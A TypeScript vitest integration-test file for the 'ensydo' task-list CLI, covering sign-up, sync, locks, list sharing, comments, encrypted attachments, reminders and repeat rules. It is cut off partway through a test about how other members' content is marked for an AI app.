import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  utimesSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { randomUUID } from 'node:crypto';
// The CLI package depends on the server's types (the typed client), so no package dependency back.
import { parseDue, parseRemind, parseRepeat, run } from '../../../apps/cli/src/cli';
import { SqliteStorage } from '../../../apps/cli/src/storage';
import { withEngine } from '../../../apps/cli/src/session';
import {
  coldCutoff,
  createHabit,
  DEFAULT_KDF,
  DEVICE_COPY,
  localDate,
  type KdfParams,
} from '@ensydo/kernel';
import { afterAll, describe, expect, it, onTestFinished, vi } from 'vitest';
import { emailLookup, setupServer } from './server';

const { app, sql } = setupServer();

/**
 * Argon2id at DEFAULT_KDF (256 MiB × 3) takes ~0.9 s per sign-up or login, and seconds under
 * load: one test here derived 10 times, 17 s of its 20 s timeout on a busy box (9twzZJNa). These
 * tests are about the CLI's flows, so its login keys come from the kernel at almost no cost, with
 * the parameters asked for mixed into the password: the same email, password and parameters give
 * the same keys, any other gives others, as at full cost (core's keys tests run that).
 * `kdfCost.real` turns the full cost on: the parameters test keeps real derivations, and the test
 * after it checks that the CLI's go through here.
 */
const kdfCost = vi.hoisted(() => ({ real: false, cheap: 0 }));
vi.mock(import('@ensydo/kernel'), async (importOriginal) => {
  const kernel = await importOriginal();
  const cheap = (password: string, kdf: KdfParams) => {
    kdfCost.cheap++;
    return {
      password: `${kdf.alg}:${kdf.opslimit}:${kdf.memlimit}:${password}`,
      kdf: { ...kdf, opslimit: 1, memlimit: 64 * 1024 },
    };
  };
  return {
    ...kernel,
    newLoginKeys: async (email, password, target = kernel.DEFAULT_KDF) => {
      if (kdfCost.real) return kernel.newLoginKeys(email, password, target);
      const low = cheap(password, target);
      return { ...(await kernel.deriveLoginKeys(email, low.password, low.kdf)), kdf: target };
    },
    deriveAllLoginKeys: async (email, password, params) => {
      if (kdfCost.real) return kernel.deriveAllLoginKeys(email, password, params);
      const low = cheap(password, params.kdf);
      const keys = await kernel.deriveAllLoginKeys(email, low.password, {
        ...params,
        kdf: low.kdf,
      });
      return { ...keys, kdf: params.kdf };
    },
  };
});

/** What the link in the confirmation email does: only confirmed emails find someone to share with. */
const confirm = (email: string) =>
  sql`update users set email_verified = true where email_hmac = ${emailLookup(email)}`;
const homes: string[] = [];
afterAll(() => homes.forEach((h) => rmSync(h, { recursive: true, force: true })));

/** A CLI user with its own home directory, talking to the app in-process. */
function cli(email: string, password = 'correct horse battery') {
  const home = mkdtempSync(join(tmpdir(), 'ensydo-cli-'));
  homes.push(home);
  let out: string[] = [];
  let err: string[] = [];
  /** Requests to fail as if the server were down, by URL */
  const down = { when: (_url: string) => false };
  /** Routes an older server doesn't have (404), by URL */
  const missing = { when: (_url: string) => false };
  /** Every request's method and path, in order */
  const calls: string[] = [];
  /** What ENSYDO_API_KEY or stdin would give for `login --key -`; how long to wait for a lock */
  const given: { apiKey: string; lockWaitMs?: number } = { apiKey: '' };
  /** `via: 'mcp'`: as ensydo mcp runs it, for an AI app */
  const runAs =
    (via?: 'mcp') =>
    async (...argv: string[]) => {
      out = [];
      err = [];
      const code = await run(argv, {
        ...(via ? { via } : {}),
        home,
        fetch: (input, init) =>
          calls.push(`${init?.method ?? 'GET'} ${new URL(String(input)).pathname}`) &&
          down.when(String(input))
            ? Promise.reject(new TypeError('fetch failed'))
            : missing.when(String(input))
              ? Promise.resolve(Response.json({ error: 'not_found' }, { status: 404 }))
              : Promise.resolve(app.request(String(input), init)),
        out: (l) => out.push(l),
        err: (l) => err.push(l),
        password: async () => password,
        apiKey: async () => given.apiKey,
        lockWaitMs: given.lockWaitMs,
      });
      return { code, out: out.join('\n'), err: err.join('\n') };
    };
  const ensydo = runAs();
  const mcp = runAs('mcp');
  const json = async <T>(...argv: string[]) => {
    const r = await ensydo(...argv, '--json');
    expect(r.err).toBe('');
    return JSON.parse(r.out) as T;
  };
  return { ensydo, mcp, json, email, home, down, missing, calls, given };
}

type Task = {
  id: string;
  code: string;
  url: string | null;
  title: string;
  done: boolean;
  list: string;
  sectionName: string | null;
  tags: string[];
  priority: number;
  start: unknown;
  body: string;
};

describe('cli dates', () => {
  it('takes only real dates for --start', () => {
    expect(parseDue('2028-02-29 9:05')).toEqual({ date: '2028-02-29', time: '09:05' });
    expect(() => parseDue('2026-02-29')).toThrow(/Not a date/);
    expect(() => parseDue('2026-02-31')).toThrow(/Not a date/);
    expect(() => parseDue('2026-13-01')).toThrow(/Not a date/);
  });
});

describe('cli for scripts and agents', () => {
  it('checks every ID and flag before changing anything', async () => {
    const a = cli(`v-${randomUUID()}@example.com`);
    await a.ensydo('signup', app.url, a.email);
    await a.ensydo('list', 'add', 'Other');
    const t = await a.json<Task>('add', 'First');
    const titles = async (...args: string[]) =>
      (await a.json<Task[]>('ls', ...args)).map((x) => x.title);

    expect((await a.ensydo('done', t.code, 'zzzz')).err).toBe('ensydo: No task "zzzz"');
    expect(await titles()).toEqual(['First']);
    expect((await a.ensydo('rm', t.code, 'zzzz')).code).toBe(1);
    expect(await titles()).toEqual(['First']);

    // A bad flag after --list: not moved.
    expect((await a.ensydo('edit', t.code, '--list', 'Other', '--due', 'soon')).code).toBe(1);
    expect((await a.json<Task>('show', t.code)).list).toBe('Inbox');
    // A bad flag after --section: no section made.
    expect((await a.ensydo('add', 'x', '--section', 'New', '--priority', 'urgent')).code).toBe(1);
    expect((await a.ensydo('edit', t.code, '--section', 'New', '--repeat', 'often')).code).toBe(1);
    expect((await a.ensydo('ls', 'Inbox')).out).not.toContain('## New');
    // A missing file: nothing attached.
    writeFileSync(join(a.home, 'a.txt'), 'a');
    expect((await a.ensydo('attach', t.code, join(a.home, 'a.txt'), '/nope')).code).toBe(1);
    expect((await a.ensydo('show', t.code)).out).not.toContain('a.txt');
  });

  it('searches like the app: umlauts, ß, file names, a typo (core search)', async () => {
    const a = cli(`search-${randomUUID()}@example.com`);
    await a.ensydo('signup', app.url, a.email);
    const taxes = await a.json<Task>('add', 'Taxes');
    await a.json<Task>('add', 'Müll rausbringen');
    await a.json<Task>('add', 'Straße fegen', '--body', 'vor dem Haus');
    await a.json<Task>('add', 'Team meeting');
    writeFileSync(join(a.home, 'Lohnsteuer-2025.pdf'), 'pdf');
    await a.ensydo('attach', taxes.code, join(a.home, 'Lohnsteuer-2025.pdf'));
    const found = async (q: string) =>
      (await a.json<Task[]>('ls', `--search=${q}`)).map((x) => x.title);
    expect(await found('muell')).toEqual(['Müll rausbringen']);
    expect(await found('STRASSE haus')).toEqual(['Straße fegen']);
    expect(await found('lohnsteuer')).toEqual(['Taxes']);
    expect(await found('meetnig')).toEqual(['Team meeting']);
    expect(await found('nothing')).toEqual([]);
  });

  it('reads tasks completed long ago (cold) only when they are asked for', async () => {
    const a = cli(`cold-${randomUUID()}@example.com`);
    await a.ensydo('signup', app.url, a.email);
    const old = await a.json<Task>('add', 'Done long ago');
    await a.json<Task>('add', 'Open');
    await a.ensydo('done', old.code);
    // As if checked off 60 days ago: an edit of the local copy only.
    const storage = SqliteStorage.open(join(a.home, 'ensydo.db'));
    const at = new Date(Date.now() - 60 * 86_400_000).toISOString();
    const rec = (await storage.all()).find(
      (r) => r.payload?.type === 'item' && r.payload.fields.title === 'Done long ago',
    )!;
    await storage.modify([rec.id], (cur) =>
      cur?.payload?.type === 'item'
        ? {
            ...cur,
            payload: { ...cur.payload, fields: { ...cur.payload.fields, completedAt: at } },
          }
        : undefined,
    );
    expect((await storage.cold(coldCutoff())).map((r) => r.id)).toEqual([rec.id]);
    storage.close();
    const titles = async (...args: string[]) =>
      (await a.json<Task[]>('ls', ...args)).map((x) => x.title);
    expect(await titles()).toEqual(['Open']);
    expect(await titles('--done')).toEqual(['Done long ago']);
    // By its code, or the start of it: found among the cold ones.
    expect((await a.json<Task>('show', old.code)).done).toBe(true);
    expect((await a.json<Task>('show', old.code.slice(0, 4))).title).toBe('Done long ago');
    await a.ensydo('reopen', old.code);
    expect((await titles()).sort()).toEqual(['Done long ago', 'Open']);
  });

  it('exits 0 when the change is saved but the sync after it fails', async () => {
    const a = cli(`o-${randomUUID()}@example.com`);
    await a.ensydo('signup', app.url, a.email);
    a.down.when = (url) => url.endsWith('/sync/push');
    const r = await a.ensydo('add', 'Offline');
    expect(r.code).toBe(0);
    expect(r.out).toMatch(/^Added /);
    expect(r.err).toMatch(
      /^ensydo: Saved here, not synced yet \(.*\)\. The next ensydo command sends it\.$/,
    );
    a.down.when = () => false;
    // The next command sends it; on another device it's there.
    expect((await a.ensydo('sync')).code).toBe(0);
    const b = cli(a.email);
    await b.ensydo('login', app.url, a.email);
    expect((await b.json<Task[]>('ls')).map((x) => x.title)).toEqual(['Offline']);
  });

  it("won't log out or log in as someone else while changes made here aren't on the server", async () => {
    const pushDown = (url: string) => url.endsWith('/sync/push');
    const sessionOf = (home: string) =>
      (JSON.parse(readFileSync(join(home, 'session.json'), 'utf8')) as { email: string }).email;
    const seenBy = async (email: string) => {
      const other = cli(email);
      await other.ensydo('login', app.url, email);
      return (await other.json<Task[]>('ls')).map((x) => x.title);
    };

    // Logout: refused while the server can't take the change; once it can, it goes first.
    const a = cli(`out-${randomUUID()}@example.com`);
    await a.ensydo('signup', app.url, a.email);
    a.down.when = pushDown;
    expect((await a.ensydo('add', 'Offline')).code).toBe(0);
    const refused = await a.ensydo('logout');
    expect(refused.code).toBe(1);
    expect(refused.err).toMatch(
      /^ensydo: 1 change not synced yet \(Can't reach .*\); run ensydo sync, or pass --force to drop it$/,
    );
    expect(sessionOf(a.home)).toBe(a.email);
    a.down.when = () => false;
    expect((await a.ensydo('logout')).out).toMatch(/^Logged out/);
    expect(existsSync(join(a.home, 'session.json'))).toBe(false);
    expect(await seenBy(a.email)).toEqual(['Offline']);

    // --force drops it.
    const b = cli(`force-${randomUUID()}@example.com`);
    await b.ensydo('signup', app.url, b.email);
    b.down.when = pushDown;
    await b.ensydo('add', 'Dropped');
    expect((await b.ensydo('logout')).code).toBe(1);
    const forced = await b.ensydo('logout', '--force');
    expect(forced.code).toBe(0);
    b.down.when = () => false;
    expect(await seenBy(b.email)).toEqual([]);

    // A login as another account: refused, still logged in as before; the same account keeps it.
    const other = cli(`other-${randomUUID()}@example.com`);
    await other.ensydo('signup', app.url, other.email);
    const c = cli(`switch-${randomUUID()}@example.com`);
    await c.ensydo('signup', app.url, c.email);
    c.down.when = pushDown;
    await c.ensydo('add', 'Mine', '--body', 'two\nlines');
    const switched = await c.ensydo('login', app.url, other.email);
    expect(switched.code).toBe(1);
    expect(switched.err).toContain(
      `ensydo: 1 change of ${c.email} on ${app.url} not synced yet (Can't reach`,
    );
    expect(sessionOf(c.home)).toBe(c.email);
    // The same account again: nothing to lose, so no check (only the sync after it fails).
    expect((await c.ensydo('login', app.url, c.email)).err).toMatch(/^ensydo: Can't reach/);
    c.down.when = () => false;
    expect((await c.ensydo('login', app.url, other.email)).code).toBe(0);
    expect(sessionOf(c.home)).toBe(other.email);
    expect(await seenBy(c.email)).toEqual(['Mine']);
  });

  it("drops the previous account's recovery key file when logging in as someone else", async () => {
    const keyFile = (home: string) => join(home, 'recovery-key');
    const b = cli(`keyfile-b-${randomUUID()}@example.com`);
    await b.ensydo('signup', app.url, b.email);

    const a = cli(`keyfile-a-${randomUUID()}@example.com`);
    await a.ensydo('signup', app.url, a.email);
    expect(existsSync(keyFile(a.home))).toBe(true);
    // An existing account in the same home: A's key must not sit there as if it were B's.
    expect((await a.ensydo('login', app.url, b.email)).code).toBe(0);
    expect(existsSync(keyFile(a.home))).toBe(false);

    // A new account over another one keeps its own key.
    const c = cli(`keyfile-c-${randomUUID()}@example.com`);
    await c.ensydo('signup', app.url, c.email);
    const first = readFileSync(keyFile(c.home), 'utf8');
    const d = `keyfile-d-${randomUUID()}@example.com`;
    expect((await c.ensydo('signup', app.url, d)).code).toBe(0);
    const second = readFileSync(keyFile(c.home), 'utf8');
    expect(second).not.toBe(first);
    expect(second.trim()).not.toBe('');
  });

  it('takes over stale locks, also old-style and unwritten ones', async () => {
    const a = cli(`l-${randomUUID()}@example.com`);
    await a.ensydo('signup', app.url, a.email);
    // No waiting: a lock not found stale at the first look is an error, however slow the machine is.
    a.given.lockWaitMs = 0;
    const dir = join(a.home, 'lock');
    const hour = new Date(Date.now() - 3_600_000);
    const holds = async (files: Record<string, string>, mtime?: Date) => {
      mkdirSync(dir);
      for (const [f, v] of Object.entries(files)) writeFileSync(join(dir, f), v);
      if (mtime) utimesSync(dir, mtime, mtime);
      const r = await a.ensydo('ls');
      expect(r.err).toBe('');
      expect(existsSync(dir)).toBe(false);
    };
    // Held by a live process (this test's), so not taken over.
    mkdirSync(dir);
    writeFileSync(join(dir, 'pid'), String(process.pid));
    expect((await a.ensydo('ls')).err).toMatch(/Another ensydo command holds/);
    rmSync(dir, { recursive: true });
    // A live PID (this test's), but another process start: a PID reused after a restart.
    const boot = readFileSync('/proc/sys/kernel/random/boot_id', 'utf8').trim();
    await holds({ owner: JSON.stringify({ pid: process.pid, start: 1, boot }), pid: '1' });
    // Another boot.
    await holds({ owner: JSON.stringify({ pid: process.pid, start: 1, boot: 'x' }) });
    // An older CLI's lock: only a PID, of a process that started after the lock was made.
    await holds({ pid: String(process.pid) }, new Date(0));
    // Of a process that's gone.
    await holds({ pid: '999999999' });
    // Made, never written, a while ago.
    await holds({}, hour);
    // Taken-over locks are cleared after a minute.
    for (const name of readdirSync(a.home).filter((n) => n.startsWith('lock.stale-')))
      utimesSync(join(a.home, name), hour, hour);
    await a.ensydo('ls');
    expect(readdirSync(a.home).filter((n) => n.startsWith('lock'))).toEqual([]);
  });
});

describe('cli reminders and repeats', () => {
  it('reads --remind as minutes before the due time and --repeat as a rule', () => {
    expect(parseRemind('0')).toEqual([0]);
    expect(parseRemind('10, 60,10')).toEqual([-10, -60]);
    expect(parseRemind('none')).toEqual([]);
    expect(() => parseRemind('soon')).toThrow(/--remind/);
    expect(parseRepeat('daily')).toEqual({ freq: 'daily', interval: 1 });
    expect(parseRepeat('every 2 weeks')).toEqual({ freq: 'weekly', interval: 2 });
    expect(parseRepeat('Every 1 month')).toEqual({ freq: 'monthly', interval: 1 });
    expect(parseRepeat('none')).toBeNull();
    expect(parseRepeat('fortnightly')).toEqual({ freq: 'weekly', interval: 2 });
    expect(() => parseRepeat('every 1st workday')).toThrow(/--repeat/);
    const last = { freq: 'monthly', interval: 1, day: 31, last: true };
    expect(parseRepeat('monthly on the last day')).toEqual(last);
    expect(parseRepeat('Last day of month')).toEqual(last);
    expect(parseRepeat('every 3 months on the last day')).toEqual({ ...last, interval: 3 });
    expect(() => parseRepeat('weekly on the last day')).toThrow(/monthly/);
  });

  it('adds a task with them, show says so, done moves it on', async () => {
    const me = cli(`rem-${randomUUID()}@example.com`);
    expect((await me.ensydo('signup', app.url, me.email)).code).toBe(0);
    const t = await me.json<Task>(
      'add',
      'Take the pill',
      '--start',
      '2030-01-10 09:00',
      '--remind',
      '0,15',
      '--repeat',
      'daily',
    );
    const shown = (await me.ensydo('show', t.id)).out;
    expect(shown).toMatch(/remind: +at the time, 15 min before/);
    expect(shown).toMatch(/repeat: +every day/);
    expect((await me.ensydo('done', t.id)).code).toBe(0);
    expect((await me.ensydo('show', t.id)).out).toMatch(/start: +2030-01-11 09:00/);
  });

  it("reads the app's phrases: a start with a time, a weekday repeat, German", async () => {
    const me = cli(`nl-${randomUUID()}@example.com`);
    expect((await me.ensydo('signup', app.url, me.email)).code).toBe(0);
    const t = await me.json<Task & { repeat: unknown }>(
      'add',
      'Standup',
      '--start',
      'tomorrow 5pm',
      '--repeat',
      'every weekday',
    );
    expect(t.start).toEqual({ date: localDate(new Date(Date.now() + 864e5)), time: '17:00' });
    expect(t.repeat).toEqual({ freq: 'weekly', interval: 1, days: [1, 2, 3, 4, 5] });
    expect((await me.ensydo('show', t.id)).out).toMatch(/repeat: +every week on Mon, Tue, Wed/);
    expect((await me.ensydo('edit', t.id, '--start', 'whenever')).code).toBe(1);
    process.env.ENSYDO_LANG = 'de';
    try {
      expect((await me.ensydo('edit', t.id, '--repeat', 'alle 2 Wochen')).code).toBe(0);
    } finally {
      delete process.env.ENSYDO_LANG;
    }
    expect((await me.json<Task & { repeat: unknown }>('show', t.id)).repeat).toEqual({
      freq: 'weekly',
      interval: 2,
    });
  });

  it("repeats on the month's last day: the start goes there, done moves it to the next", async () => {
    const me = cli(`last-${randomUUID()}@example.com`);
    expect((await me.ensydo('signup', app.url, me.email)).code).toBe(0);
    const t = await me.json<Task>(
      'add',
      'Pay rent',
      '--start',
      '2030-01-10',
      '--repeat',
      'monthly on the last day',
    );
    const shown = (await me.ensydo('show', t.id)).out;
    expect(shown).toMatch(/start: +2030-01-31/);
    expect(shown).toMatch(/repeat: +every month on the last day/);
    expect((await me.ensydo('done', t.id)).code).toBe(0);
    expect((await me.ensydo('show', t.id)).out).toMatch(/start: +2030-02-28/);
  });

  it('sets, moves with the repeat and clears a deadline with its reminders', async () => {
    expect(parseRemind('60', '--deadline-remind', 'deadline')).toEqual([-60]);
    expect(() => parseDue('soon', new Date(), '--deadline')).toThrow(/--deadline is/);
    const me = cli(`deadline-${randomUUID()}@example.com`);
    expect((await me.ensydo('signup', app.url, me.email)).code).toBe(0);
    const t = await me.json<Task & { deadline: unknown; deadlineReminders: number[] }>(
      'add',
      'File taxes',
      '--due',
      '2030-01-10',
      '--repeat',
      'weekly',
      '--deadline',
      '2030-01-12 17:00',
      '--deadline-remind',
      '0,60',
    );
    expect(t.deadline).toEqual({ date: '2030-01-12', time: '17:00' });
    expect(t.deadlineReminders).toEqual([0, -60]);
    expect((await me.ensydo('show', t.id)).out).toMatch(
      /deadline: +2030-01-12 17:00, remind at the time, 60 min before/,
    );
    // The deadline keeps its distance to the start.
    expect((await me.ensydo('done', t.id)).code).toBe(0);
    expect((await me.ensydo('show', t.id)).out).toMatch(/deadline: +2030-01-19 17:00/);

    // Nothing written when a flag is wrong.
    const bad = await me.ensydo('edit', t.id, '--title', 'Changed', '--deadline-remind', 'soon');
    expect(bad.code).toBe(1);
    expect(bad.err).toMatch(/--deadline-remind is minutes before the deadline/);
    expect((await me.ensydo('show', t.id)).out).toMatch(/File taxes/);

    expect((await me.ensydo('edit', t.id, '--deadline', 'none')).code).toBe(0);
    const cleared = await me.json<{ deadline: unknown; deadlineReminders: number[] }>('show', t.id);
    expect(cleared).toMatchObject({ deadline: null, deadlineReminders: [] });
    const lonely = await me.ensydo('edit', t.id, '--deadline-remind', '10');
    expect(lonely.code).toBe(1);
    expect(lonely.err).toMatch(/needs a deadline/);
  });
});

describe('cli', () => {
  it('signs up, shares a list with another user, and both edit it', async () => {
    const agent = cli(`agent-${randomUUID()}@example.com`);
    const carol = cli(`carol-${randomUUID()}@example.com`);

    const up = await agent.ensydo('signup', app.url, agent.email);
    expect(up.code).toBe(0);
    expect(up.out).toMatch(/Recovery key/);
    expect((await carol.ensydo('signup', app.url, carol.email)).code).toBe(0);
    await confirm(carol.email);
    expect((await agent.json<{ name: string }[]>('lists')).map((l) => l.name)).toEqual(['Inbox']);

    // A list with a section, made on the fly.
    expect((await agent.ensydo('list', 'add', 'Agents')).code).toBe(0);
    const added = await agent.json<Task>(
      'add',
      'Deploy Ensydo',
      '--list',
      'agents',
      '--section',
      'ops',
      '--tag',
      '#ops',
      '--priority',
      'high',
      // The old name of --start, as agents' scripts still use it
      '--due',
      '2026-10-20 9:30',
      '--body',
      'Stack in ops',
    );
    expect(added).toMatchObject({
      title: 'Deploy Ensydo',
      list: 'Agents',
      sectionName: 'ops',
      tags: ['ops'],
      priority: 3,
      start: { date: '2026-10-20', time: '09:30' },
    });
    const sub = await agent.json<Task>('add', 'Write README', '--parent', added.code.slice(0, 8));
    expect(sub).toMatchObject({ list: 'Agents', sectionName: 'ops' });
    const listing = await agent.ensydo('ls', 'Agents');
    expect(listing.out).toContain('## ops');
    expect(listing.out).toMatch(
      /\[ \] [0-9A-Za-z]{8} {2}Deploy Ensydo {2}!high {2}#ops {2}start 2026-10-20 09:30/,
    );
    expect(listing.out).toMatch(/\n {4}\[ \] [0-9A-Za-z]{8} {2}Write README/);
    // A note: marked [n], nothing to finish.
    const note = await agent.json<Task>(
      'add',
      'Runbook',
      '--note',
      '--list',
      'Agents',
      '--body',
      '# Steps',
    );
    expect(note).toMatchObject({ kind: 'note', title: 'Runbook', body: '# Steps' });
    expect((await agent.ensydo('ls', 'Agents')).out).toMatch(
      /\[n\] [0-9A-Za-z]{8} {2}Runbook {2}…/,
    );
    // Moved to another list (a copy under a new ID), it's still found by its old code and link.
    await agent.ensydo('list', 'add', 'Elsewhere');
    expect((await agent.ensydo('edit', note.code, '--list', 'Elsewhere')).code).toBe(0);
    const moved = await agent.json<Task>('show', note.code);
    expect(moved).toMatchObject({ title: 'Runbook', list: 'Elsewhere' });
    expect(moved.code).not.toBe(note.code);
    expect(moved.url).toBe(`${app.url}/t/${moved.code}`);
    expect((await agent.json<Task>('show', note.url!)).id).toBe(moved.id);
    note.code = moved.code;
    const finished = await agent.ensydo('done', note.code.slice(0, 8));
    expect(finished.code).not.toBe(0);
    expect(finished.err).toMatch(/is a note/);
    expect((await agent.ensydo('rm', note.code.slice(0, 8))).code).toBe(0);
    // A task moves with its subtasks, which stay under it.
    const big = await agent.json<Task>('add', 'Big', '--list', 'Agents');
    await agent.ensydo('add', 'Small', '--parent', big.code);
    expect((await agent.ensydo('edit', big.code, '--list', 'Elsewhere')).code).toBe(0);
    const there = await agent.json<Task[]>('ls', 'Elsewhere');
    const bigThere = there.find((t) => t.title === 'Big')!;
    expect(there.find((t) => t.title === 'Small')).toMatchObject({ parent: bigThere.id });
    expect((await agent.ensydo('rm', bigThere.code)).code).toBe(0);

    // Sharing: carol accepts, sees the tasks, ticks one off; the agent sees it.
    const shared = await agent.ensydo('share', 'Agents', carol.email);
    expect(shared.code).toBe(0);
    expect(shared.out).toMatch(/Their fingerprint: [0-9a-f]{4} /);
    const invites = await carol.ensydo('invites');
    expect(invites.out).toContain(`"Agents" from ${agent.email}`);
    const inviteId = /^([0-9A-Za-z]{8})/.exec(invites.out)![1]!;
    expect((await carol.ensydo('accept', inviteId)).out).toBe('Joined "Agents".');
    const seen = await carol.json<Task[]>('ls', 'Agents');
    expect(seen.map((t) => t.title).sort()).toEqual(['Deploy Ensydo', 'Write README']);
    expect((await carol.ensydo('done', sub.code.slice(0, 6))).code).toBe(0);
    expect(
      (await carol.ensydo('edit', added.code.slice(0, 6), '--append', 'Use port 56530')).code,
    ).toBe(0);
    expect((await agent.json<Task[]>('ls', 'Agents', '--done')).map((t) => t.title)).toEqual([
      'Write README',
    ]);
    expect((await agent.json<Task>('show', added.code.slice(0, 6))).body).toBe(
      'Stack in ops\n\nUse port 56530',
    );

    // A list made in a shared area is shared along: carol joins it without being asked. Lists
    // don't go inside lists any more.
    expect((await agent.ensydo('area', 'add', 'Team')).code).toBe(0);
    expect((await agent.ensydo('share', 'Team', carol.email)).out).toMatch(
      /^Invited .+ to "Team" and its lists\./,
    );
    const teamInvite = /^([0-9A-Za-z]{8})/.exec((await carol.ensydo('invites')).out)![1]!;
    expect((await carol.ensydo('accept', teamInvite)).code).toBe(0);
    expect((await agent.ensydo('list', 'add', 'Ideas', '--area', 'Team')).out).toMatch(
      /^Created list [0-9A-Za-z]{8} in Team, shared with its members\.$/,
    );
    expect((await carol.json<{ name: string }[]>('lists')).map((l) => l.name).sort()).toEqual([
      'Agents',
      'Ideas',
      'Inbox',
      'Team',
    ]);
    expect((await carol.ensydo('invites')).out).toBe('No invitations.');
    expect((await agent.ensydo('list', 'add', 'Someday', '--parent', 'Ideas')).err).toBe(
      "ensydo: Lists don't go inside lists: put it in an area with --area <area>",
    );

    // Removing a member: the list gets a new key, which the remaining members pick up on their
    // next sync, so they still read what's written with it; the removed one is out.
    const dana = cli(`dana-${randomUUID()}@example.com`);
    expect((await dana.ensydo('signup', app.url, dana.email)).code).toBe(0);
    await confirm(dana.email);
    expect((await agent.ensydo('share', 'Agents', dana.email)).code).toBe(0);
    const danaInvite = /^([0-9A-Za-z]{8})/.exec((await dana.ensydo('invites')).out)![1]!;
    expect((await dana.ensydo('accept', danaInvite)).code).toBe(0);
    expect((await agent.ensydo('unshare', 'Agents', dana.email)).out).toBe(
      `Removed ${dana.email} from "Agents".`,
    );
    const rotated = await agent.json<Task>('add', 'After the new key', '--list', 'Agents');
    expect((await carol.json<Task[]>('ls', 'Agents')).map((t) => t.title)).toContain(
      'After the new key',
    );
    expect((await carol.ensydo('rm', rotated.code.slice(0, 8))).code).toBe(0);
    expect((await dana.json<{ name: string }[]>('lists')).map((l) => l.name)).toEqual(['Inbox']);
    expect((await agent.ensydo('unshare', 'Agents', dana.email)).err).toMatch(/isn't a member/);

    // Comments: both sides see them under show, named by email.
    expect(
      (await agent.ensydo('comment', added.code.slice(0, 6), 'Deployed in **#943**')).code,
    ).toBe(0);
    expect((await carol.ensydo('comment', added.code.slice(0, 6), 'Thanks')).code).toBe(0);
    const shown = (await agent.ensydo('show', added.code.slice(0, 6))).out;
    expect(shown).toContain(`--- ${agent.email}, `);
    expect(shown).toContain('\nDeployed in **#943**\n');
    expect(shown).toContain(`--- ${carol.email}, `);
    expect(shown.trimEnd().endsWith('\nThanks')).toBe(true);
    // Own comments can be edited, others' can't.
    const comments = (
      await agent.json<{ comments: { id: string; author: string }[] }>('show', added.code)
    ).comments;
    const [mineC, theirs] = [comments[0]!.id, comments[1]!.id];
    expect(
      (await agent.ensydo('comment', added.code, 'Deployed in #944', '--edit', mineC)).code,
    ).toBe(0);
    expect((await agent.ensydo('show', added.code)).out).toContain('\nDeployed in #944\n');
    expect((await agent.ensydo('comment', added.code, 'x', '--edit', theirs)).err).toMatch(
      /author/,
    );

    // Attachments: encrypted on the way up, readable by the other member.
    const log = join(agent.home, 'deploy.log');
    writeFileSync(log, 'all green\n'.repeat(1000));
    expect((await agent.ensydo('attach', added.code.slice(0, 6), log)).out).toBe(
      'Attached 1 file(s) to "Deploy Ensydo".',
    );
    expect((await carol.ensydo('show', added.code.slice(0, 6))).out).toContain(
      'file:     deploy.log (10 KB)',
    );
    const saved = join(carol.home, 'copy.log');
    expect(
      (await carol.ensydo('file', added.code.slice(0, 6), 'deploy.log', '--out', saved)).code,
    ).toBe(0);
    expect(readFileSync(saved, 'utf8')).toBe('all green\n'.repeat(1000));
    expect((await carol.ensydo('file', added.code.slice(0, 6), 'nope.txt')).err).toMatch(/No file/);
    // The name is the uploader's: an existing file stays unless --force.
    writeFileSync(saved, 'mine');
    expect(
      (await carol.ensydo('file', added.code.slice(0, 6), 'deploy.log', '--out', saved)).err,
    ).toMatch(/exists; pass --force/);
    expect(readFileSync(saved, 'utf8')).toBe('mine');
    expect(
      (await carol.ensydo('file', added.code.slice(0, 6), 'deploy.log', '--out', saved, '--force'))
        .code,
    ).toBe(0);
    expect(readFileSync(saved, 'utf8')).toBe('all green\n'.repeat(1000));

    // Assigning: to members of the shared list only; carol finds it under --mine.
    expect((await agent.ensydo('edit', added.code.slice(0, 6), '--assign', carol.email)).code).toBe(
      0,
    );
    expect((await carol.json<Task[]>('ls', '--mine')).map((t) => t.title)).toEqual([
      'Deploy Ensydo',
    ]);
    expect((await carol.ensydo('show', added.code.slice(0, 6))).out).toContain(
      `assigned: ${carol.email}`,
    );
    expect((await agent.ensydo('ls', 'Agents')).out).toContain(`@${carol.email.split('@')[0]}`);
    expect(
      (await agent.ensydo('add', 'x', '--assign', 'nobody@example.com', '--list', 'Agents')).err,
    ).toMatch(/isn't a member of "Agents"/);
    expect((await agent.ensydo('add', 'x', '--assign', carol.email)).err).toMatch(/isn't shared/);
    const mine = await agent.json<Task & { assigneeEmail: string }>(
      'add',
      'Mine',
      '--list',
      'Agents',
      '--assign',
      'me',
    );
    expect(mine.assigneeEmail).toBe(agent.email);
    expect((await agent.ensydo('edit', mine.code.slice(0, 6), '--assign', 'none')).code).toBe(0);
    expect(await agent.json<Task[]>('ls', '--mine')).toEqual([]);
    expect((await agent.ensydo('rm', mine.code.slice(0, 6))).code).toBe(0);

    // Trash, and errors that say what's wrong.
    // Its subtask goes to the trash with it, as in the app.
    expect((await agent.ensydo('rm', added.code.slice(0, 6))).code).toBe(0);
    expect(await carol.json<Task[]>('ls', 'Agents', '--all')).toEqual([]);
    expect((await agent.ensydo('show', 'zzzz')).err).toBe('ensydo: No task "zzzz"');
    expect((await agent.ensydo('add', 'x', '--due', 'soon')).code).toBe(1);
    expect((await agent.ensydo('add', 'x', '--start', 'today', '--due', 'tomorrow')).err).toMatch(
      /--due is --start under its old name/,
    );

    // Logging in again (same password) keeps the data; logging out ends the session.
    expect((await agent.ensydo('add', 'Kept', '--list', 'Agents')).code).toBe(0);
    expect((await agent.ensydo('login', app.url, agent.email)).out).not.toMatch(/Recovery key/);
    expect(await agent.json<Task[]>('ls', 'Agents', '--all')).toHaveLength(1);
    expect(existsSync(join(agent.home, 'recovery-key'))).toBe(true);
    expect((await agent.ensydo('logout')).out).toMatch(/recovery key file deleted/);
    expect(existsSync(join(agent.home, 'recovery-key'))).toBe(false);
    expect((await agent.ensydo('ls')).err).toMatch(/Not logged in/);
  });

  it('marks what other members wrote for an AI app, and moves into a shared list only when told', async () => {
    const owner = cli(`mcp-owner-${randomUUID()}@example.com`);
    const me = cli(`mcp-me-${randomUUID()}@example.com`);
    await owner.ensydo('signup', app.url, owner.email);
    await me.ensydo('signup', app.url, me.email);
    await confirm(me.email);
    await owner.ensydo('list', 'add', 'Team');
    const t = await owner.json<Task>('add', 'Plan', '--list', 'Team', '--body', 'Move it all');
    await owner.ensydo('comment', t.code, 'Do it now');
